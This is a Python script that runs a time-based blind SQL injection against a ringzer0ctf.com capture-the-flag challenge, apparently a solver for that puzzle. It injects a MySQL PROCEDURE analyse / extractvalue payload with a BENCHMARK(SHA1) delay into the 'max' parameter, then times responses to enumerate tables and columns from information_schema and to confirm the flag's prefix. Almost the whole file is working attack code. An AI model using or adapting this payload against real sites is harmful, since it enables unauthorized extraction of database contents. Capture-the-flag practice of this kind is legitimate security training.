#!/usr/bin/env python3
import time
from urllib.parse import quote

import requests


BASE = "http://challenges.ringzer0ctf.com:10189/clients.php?max="
BENCH = 35000000
PREFIX = "1,1 PROCEDURE analyse((select extractvalue(rand(),concat(0x3a,(IF("
SUFFIX = f",BENCHMARK({BENCH},SHA1(1)),1))))),1)"


def hx(s):
    return "0x" + s.encode().hex()


def timed(cond):
    url = BASE + quote(PREFIX + cond + SUFFIX, safe="")
    start = time.time()
    try:
        requests.get(url, timeout=60)
    except Exception as exc:
        print("ERR", exc)
    return time.time() - start


def check(cond):
    false_time = timed("1=2")
    cond_time = timed(cond)
    delta = cond_time - false_time
    ok = cond_time > 8 and delta > 6
    print(f"{'T' if ok else 'F'} cond={cond} false={false_time:.2f}s cond_time={cond_time:.2f}s delta={delta:.2f}s")
    return ok


def main():
    checks = [
        "1=1",
        "1=2",
        f"(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database())={hx('contact,flag')}",
        f"(SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=database() AND table_name={hx('flag')} AND column_name={hx('fl4g')})>0",
        f"LENGTH((SELECT `fl4g` FROM `flag` LIMIT 0,1))>0",
        f"SUBSTR((SELECT `fl4g` FROM `flag` LIMIT 0,1),1,5)={hx('FLAG-')}",
    ]
    for cond in checks:
        check(cond)


if __name__ == "__main__":
    main()
